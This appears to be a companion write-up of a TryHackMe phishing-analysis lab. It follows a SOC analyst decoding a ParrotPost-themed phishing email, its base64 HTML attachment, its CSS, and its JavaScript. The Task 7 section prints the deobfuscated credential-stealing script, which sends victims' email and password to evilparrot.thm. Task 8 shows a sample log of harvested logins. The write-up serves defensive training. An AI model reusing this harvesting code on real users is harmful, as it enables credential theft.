# ParrotPost Phishing Analysis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-65A45B372987D020`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: ParrotPost Phishing Analysis.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/ParrotPost%20Phishing%20Analysis.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Reveal how attackers can craft client-side credential-stealing webpages that evade detection by security tools.

## Concept

Download Task Files While working as a SOC Analyst for _Flying-Sec_, you receive an incoming report from senior executive Paul Feathers. Paul recently received an email from _ParrotPost_, a legitimate company email tool, asking him to log into his account to resolve an issue with his account information. Your task is to investigate the email and determine whether it is a legitimate request or a phishing attempt. The EML file can be accessed on the AttackBox under /root/Rooms/ParrotPost. However, it is also attached to this task and available for download. Answer the questions below I am ready to proceed with the analysis! Correct Answer

## Objective

Reproduce the documented solution for ParrotPost Phishing Analysis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Task 3 Email Headers
- Task 4 Email Attachment Analysis
- Task 5 HTML Obfuscation
- Task 6 CSS Obfuscation

## Tools

strings, file, cyberchef, whois

## Phases

### analysis: Task 3  Email Headers

Let's talk about analyzing email files. Emails are comprised of several components, including the header, body, and, if applicable, any attachments. The standard that emails generally follow is defined by the _Internet Engineering Task Force (IETF)_, specifically in RFC 5322, which specifies the syntax and semantics of email messages, and the RFC 2045-2049 series, which defines the _Multipurpose Internet Mail Extensions (MIME)_ standard for email messages on the Internet. Email Headers The email

Documented artifact:
root@ip-10-10-14-173:~/Rooms/ParrotPost# subl URGENTParrotPostAccountUpdateRequired.eml

https://mxtoolbox.com/Public/Tools/EmailHeaders.aspx?huid=a53d8e12-e10a-48cd-8af4-fee867c7711f

|Header Name|Header Value|
|---|---|
|MIME-Version|1.0|
|Date|Sun, 30 Apr 2023 20:50:15 -0000|
|Message-Id||
|Subject|URGENT: ParrotPost Account Update Required|
|From|Parrot Post Webmail |
|Return-Path||
|Reply-To|Parrot Post Webmail |
|To|Paul Feathers |
|X-Custom-Header|<REDACTED_FLAG>|
|Content-Type|multipart/mixed; boundary="0000000000007bfc3205fa937852"|
|X-Priority|1 (Highest)|
|Importance|High|
|Authentication-Results|mailin005.flying-sec.thm; dmarc=none (p=none dis=none) header.from=postparrot.thm|

https://mha.azurewebsites.net/

https://iplocation.io/ip/{target_ip}

https://www.iplocation.net/ip-lookup

#### Geolocation data from [IPGeolocation.io](https://www.iplocation.net/go/ipgeolocation) (Product: API, real-time)

IP ADDRESS:{target_ip}

![](https://www.iplocation.n

### analysis: Task 4  Email Attachment Analysis

Download Task Files As we discovered by looking at the .eml file in a text editor, the email Paul received contains an embedded attachment named _"ParrotPostACTIONREQUIRED.htm."_ Based on this file type and the listed Content-Type, this is an HTML (Hypertext Markup Language) file used to create a web page or document that can be viewed in a web browser. Some email filters or security systems may be configured to block or quarantine certain file types, such as HTML files. By using alternatives li

Documented artifact:

            var b64 = "PCFET0NUWVBFIGh0bWw+PGh0bWw+PGhlYWQ+PHRpdGxlPlBhcnJvdFBvc3QgTG9naW48L3RpdGxlPjxtZXRhIGNoYXJzZXQ9IlVURi04Ij48bWV0YSBuYW1lPSJ2aWV3cG9ydCIgY29udGVudD0id2lkdGg9ZGV2aWNlLXdpZHRoLCBpbml0aWFsLXNjYWxlPTEuMCI+PHN0eWxlPmJvZHl7Zm9udC1mYW1pbHk6QXJpYWwsc2Fucy1zZXJpZjt9aW5wdXRbdHlwZT1wYXNzd29yZF0saW5wdXRbdHlwZT10ZXh0XXt3aWR0aDoxMDAlO31ib2R5e2JhY2tncm91bmQtY29sb3I6I2YyZjJmMjt9aDEsW2NsYXNzfj1mb3Jnb3QtcGFzc3dvcmRde3RleHQtYWxpZ246Y2VudGVyO31mb3JtLGlucHV0W3R5cGU9cGFzc3dvcmRdLGJ1dHRvbixpbnB1dFt0eXBlPXRleHRde3BhZGRpbmctbGVmdDouMjA4MzMzMzMzaW47fWgxe21hcmdpbi10b3A6LjUyMDgzMzMzM2luO31mb3Jte2JhY2tncm91bmQtY29sb3I6I2ZmZjt9aW5wdXRbdHlwZT10ZXh0XSxpbnB1dFt0eXBlPXBhc3N3b3JkXXtwYWRkaW5nLWJvdHRvbTo5cHQ7fWZvcm0saW5wdXRbdHlwZT1wYXNzd29yZF0sYnV0dG9uLGlucHV0W3R5cGU9dGV4dF17cGFkZGluZy1yaWdodDouMjA4MzMzMzMzaW47fVtjbGFzc349Zm9yZ290LXBhc3N3b3JkXXttYXJnaW4tdG9wOjEuMjVwYzt9aW5wdXRbdHlwZT10ZXh0XSxpbnB1dFt0eXBlPXBhc3N3b3JkXXtwYWRkaW5nLXRvcDo5cHQ7fVtjbGFzc349Zm9yZ290LXBhc3N3b3JkXXtmb

### analysis: Task 5  HTML Obfuscation

HTML Entity Decoding Analyzing our "decoded_webpage.html" file is a little daunting as this file isn't made to be human-readable. This is because it's been compressed into a minified form, which means that all unnecessary characters, such as spaces, line breaks, and some comments, have been removed to reduce the file size. Minified code is often used in web development to reduce the loading time of web pages since smaller files can be loaded faster. However, it can make the code harder to read a

Documented artifact:
ParrotPost Secure Webmail LoginEmail:Password:<REDACTED_SECRET> Password?

### analysis: Task 6  CSS Obfuscation

CSS (Cascading Style Sheets) is a web language used for declaring the visual design of a web page written in HTML. CSS allows web developers to separate the presentation of a document from its content, making it easier to create and maintain visually appealing web pages. CSS can also be embedded directly into an existing HTML document using the element. In our file, the CSS stylesheet makes up a good portion at the beginning of the document and is contained within the opening and closing tags. T

**Expected:** https://www.cleancss.com/css-beautify/

body{
    font-family:Arial,sans-serif;
}
input[type=password],input[type=text]{
    width:100%;
}
body{
    background-color:#f2f2f2;
}
h1,[class~=forgot-password]{
    text-align:center;
}
form,input[type=password],button,input[type=text]{
    padding-left:.208333333in;
}
h1{
    margin-top:.520833333in;
}
form{
    background-color:#fff;
}
input[type=text],input[type=password]{
    padding-bottom:9pt;
}
form,input[type=password],button,input[type=text]{
    padding-right:.208333333in;
}
[class~=forgot-password]{
    margin-top:1.25pc;
}
input[type=text],input[type=password]{
    padding-top:9pt;
}
[class~=forgot-password]{
    font-size:.75pc;
}
input[type=password],input[type=text]{
    margin-left:0;
}
input[type=password],input[type=text]{
    margin-bottom:6pt;
}
input[type=text],input[type=password]{
    margin-right:0;
}
form{
    border-radius:.3125pc;
}
form{
    box-shadow:0 0 7.5pt rgba(0,0,0,.2);
}
input[type=text],input[type

### analysis: Task 7  JavaScript Obfuscation

So far, we have uncovered that the attached .htm file renders an HTML login form, and an inline stylesheet is used to define the webpage's design. However, where is the login form sending its captured data? And what happens after we submit credentials? To find these answers, we must look at the final piece of this file inside the tag. JavaScript is often used in login forms to perform client-side form validation asynchronously and to send the user's credentials to the server for authentication.

Documented artifact:
https://beautifier.io/

    const form = document.getElementById("login-form");
const loginButton = document.getElementById("login-button");
let errorMessage = null;
form.addEventListener("submit", (event) => {
    /*prevent the form from submitting normally*/
    event.preventDefault(); /*get the username and password input values and set them to variables*/
    const email = document.getElementById("email").value;
    const password = <REDACTED_SECRET>"password").value; /*create a new HTTP request object for our evil server*/
    const xhr = new XMLHttpRequest(); /*encode the email and password using encodeURIComponent*/
    const encodedEmail = encodeURIComponent(email);
    const encodedPassword = encodeURIComponent(password); /*add the encoded email and password as query parameters in the GET request*/
    const url = `http://evilparrot.thm:8080/cred-capture.php?email=${encodedEmail}&password=<REDACTED_SECRET>`;
    xhr.open("GET", url, true); /*send the GET

**Expected:** output in our file with the original JavaScript code we copied.

### analysis: Task 8  Putting It All Together

Start Machine Through our investigation, we manually decoded and inferred the true nature of this webpage. To summarize, this is a login page that impersonates the legitimate ParrotPost website to capture user credentials for malicious purposes. The JavaScript code listens for the login form submission event and sends an HTTP GET request to another URL location, which is clearly not the _actual_ ParrotPost login endpoint. Detonating the Form Interacting with this malicious webpage isn't somethin

Documented artifact:
https://www.ncsc.gov.uk/guidance/whaling-how-it-works-and-what-your-organisation-can-do-about-it

<REDACTED_FLAG> Status: SUCCESS! Credentials have been stolen and appended to http://evilparrot.thm:8080/creds.txt

http://evilparrot.thm:8080/creds.txt

2023-04-25 14:21:51 - Email Address: 'mhoppus72@gmail.com', Password: <REDACTED_SECRET>'
2023-04-26 21:45:32 - Email Address: 'chris.smith@zebramail.com', Password: <REDACTED_SECRET>'
2023-04-27 08:15:21 - Email Address: 'sara.jackson@acme.com', Password: <REDACTED_SECRET>'
2023-04-27 12:30:45 - Email Address: 'mike.wilson@outlook.com', Password: <REDACTED_SECRET>'
2023-04-27 18:20:11 - Email Address: 'jessica.parker@googlemail.com', Password: <REDACTED_SECRET>'
2023-04-28 09:40:23 - Email Address: 'steven.roberts@protonmail.com', Password: <REDACTED_SECRET>'
2023-04-28 13:50:17 - Email Address: 'karen.white@icloud.com', Password: <REDACTED_SECRET>'
2023-04-28 16:10:05 - Email Address: 'brian.douglas@yandex.com', Pa

**Expected:** Show Split View button at the top-right of the page.

### analysis: Task 9  Conclusion

You should now better understand how to identify and analyze phishing attacks that attempt to steal user credentials. You have learned to use various tools to inspect and analyze suspicious emails and attachments and recognize and decode different obfuscation techniques used in malicious HTML, CSS, and JavaScript code. Remember, the analysis doesn't end here; it's always a good idea to report malicious domains and IP addresses to help protect yourself and others from future attacks. Domain regis

**Expected:** https://www.whois.com/whois/evilparrot.com

not taken Registrar Abuse Contact Email: abuse@NameBright.com

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `ParrotPost Phishing Analysis.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/ParrotPost%20Phishing%20Analysis.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
